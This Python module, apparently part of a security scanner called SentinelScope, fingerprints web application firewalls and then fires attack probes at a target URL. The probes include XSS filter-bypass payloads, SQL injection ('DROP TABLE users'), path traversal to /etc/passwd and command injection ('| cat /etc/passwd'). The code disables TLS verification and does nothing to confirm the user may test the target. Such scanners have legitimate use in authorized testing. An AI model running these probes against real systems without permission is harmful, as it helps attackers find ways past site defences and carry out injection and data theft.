"""
SentinelScope - WAF Analyzer
Detects and analyzes Web Application Firewall (WAF) configurations
"""

from __future__ import annotations

import httpx
import re
from typing import Dict, List, Optional
import logging

logger = logging.getLogger(__name__)


class WAFAnalyzer:
    """
    Analyzer for detecting and analyzing WAF configurations.
    Identifies WAF bypass techniques and weaknesses.
    """

    def __init__(self, timeout: int = 15):
        self.timeout = timeout
        self.waf_detected = False
        self.waf_type = None
        self.bypass_techniques = []

    async def detect_waf(self, target_url: str) -> Dict:
        """Detect WAF presence and type"""
        waf_signatures = {
            "Cloudflare": ["CF-Ray", "CF-Cache-Status", "cf_clearance"],
            "AWS WAF": ["x-amzn-RequestId", "x-amzn-waf"],
            "ModSecurity": ["ModSecurity", "mod_security"],
            "Imperva": ["_Incapsula_Resource", "incap_ses"],
            "Akamai": ["AkamaiGHost", "x-akamai"],
            "Barracuda": ["barra_counter_session"],
            "Sucuri": ["sucuri"],
            "Wordfence": ["wordfence"],
        }

        try:
            async with httpx.AsyncClient(verify=False, timeout=self.timeout) as client:
                response = await client.get(target_url)

                for waf_name, signatures in waf_signatures.items():
                    for sig in signatures:
                        if sig in response.headers or sig.lower() in str(response.headers).lower():
                            self.waf_detected = True
                            self.waf_type = waf_name
                            logger.info(f"🔴 WAF detectado: {waf_name}")
                            return {
                                "waf_detected": True,
                                "waf_type": waf_name,
                                "signature": sig
                            }

                # Check response content for WAF indicators
                if "just a moment" in response.text.lower() or "checking your browser" in response.text.lower():
                    self.waf_detected = True
                    self.waf_type = "Unknown"
                    logger.info("🔴 WAF detectado: Challenge page")
                    return {
                        "waf_detected": True,
                        "waf_type": "Unknown",
                        "indicator": "Challenge page"
                    }

        except Exception as e:
            logger.error(f"Erro ao detectar WAF: {str(e)}")

        return {
            "waf_detected": False,
            "waf_type": None
        }

    async def test_waf_bypass_techniques(self, target_url: str) -> List[Dict]:
        """Test various WAF bypass techniques"""
        bypass_results = []

        techniques = [
            {
                "name": "Case Variation",
                "payloads": ["<ScRiPt>", "<SCRIPT>", "<script>"],
                "description": "Bypass case-sensitive WAF rules"
            },
            {
                "name": "Encoding",
                "payloads": [
                    "<script>",
                    "%3Cscript%3E",
                    "&#60;script&#62;",
                    "\\x3cscript\\x3e"
                ],
                "description": "Bypass encoding-based WAF rules"
            },
            {
                "name": "Comment Injection",
                "payloads": [
                    "<script/**/> ",
                    "<script /*!50000*/> ",
                    "<script /**/>alert(1)</script>"
                ],
                "description": "Bypass WAF using comments"
            },
            {
                "name": "Null Byte Injection",
                "payloads": [
                    "<script%00>",
                    "script%00.php"
                ],
                "description": "Bypass WAF with null bytes"
            },
            {
                "name": "Unicode Encoding",
                "payloads": [
                    "\\u003cscript\\u003e",
                    "\\u0065val"
                ],
                "description": "Bypass WAF with Unicode"
            },
        ]

        try:
            async with httpx.AsyncClient(verify=False, timeout=self.timeout) as client:
                for technique in techniques:
                    for payload in technique["payloads"]:
                        try:
                            response = await client.get(
                                f"{target_url}?test={payload}",
                                follow_redirects=False
                            )

                            if response.status_code != 403 and response.status_code != 406:
                                bypass_results.append({
                                    "technique": technique["name"],
                                    "payload": payload,
                                    "status": response.status_code,
                                    "description": technique["description"],
                                    "success": True
                                })
                                logger.info(f"✅ WAF Bypass: {technique['name']}")

                        except:
                            pass

        except Exception as e:
            logger.error(f"Erro ao testar WAF bypass: {str(e)}")

        return bypass_results

    async def analyze_waf_rules(self, target_url: str) -> Dict:
        """Analyze WAF rules and patterns"""
        rules = {
            "sql_injection_blocked": False,
            "xss_blocked": False,
            "path_traversal_blocked": False,
            "command_injection_blocked": False,
        }

        test_payloads = {
            "sql_injection_blocked": ["1' OR '1'='1", "1; DROP TABLE users--"],
            "xss_blocked": ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>"],
            "path_traversal_blocked": ["../../../etc/passwd", "..\\..\\..\\windows\\system32"],
            "command_injection_blocked": ["; ls -la", "| cat /etc/passwd"],
        }

        try:
            async with httpx.AsyncClient(verify=False, timeout=self.timeout) as client:
                for rule_type, payloads in test_payloads.items():
                    for payload in payloads:
                        try:
                            response = await client.get(
                                f"{target_url}?test={payload}",
                                follow_redirects=False
                            )

                            if response.status_code in [403, 406]:
                                rules[rule_type] = True
                                logger.info(f"🔴 WAF Rule: {rule_type}")
                                break

                        except:
                            pass

        except Exception as e:
            logger.error(f"Erro ao analisar regras WAF: {str(e)}")

        return rules

    async def run_full_waf_analysis(self, target_url: str) -> Dict:
        """Run full WAF analysis"""
        logger.info("🔍 Analisando WAF...")

        waf_detection = await self.detect_waf(target_url)

        bypass_techniques = []
        waf_rules = {}

        if waf_detection["waf_detected"]:
            logger.info(f"🔴 WAF detectado: {waf_detection['waf_type']}")
            bypass_techniques = await self.test_waf_bypass_techniques(target_url)
            waf_rules = await self.analyze_waf_rules(target_url)

        return {
            "waf_detected": waf_detection["waf_detected"],
            "waf_type": waf_detection.get("waf_type"),
            "bypass_techniques": bypass_techniques,
            "waf_rules": waf_rules,
            "total_bypasses": len(bypass_techniques)
        }
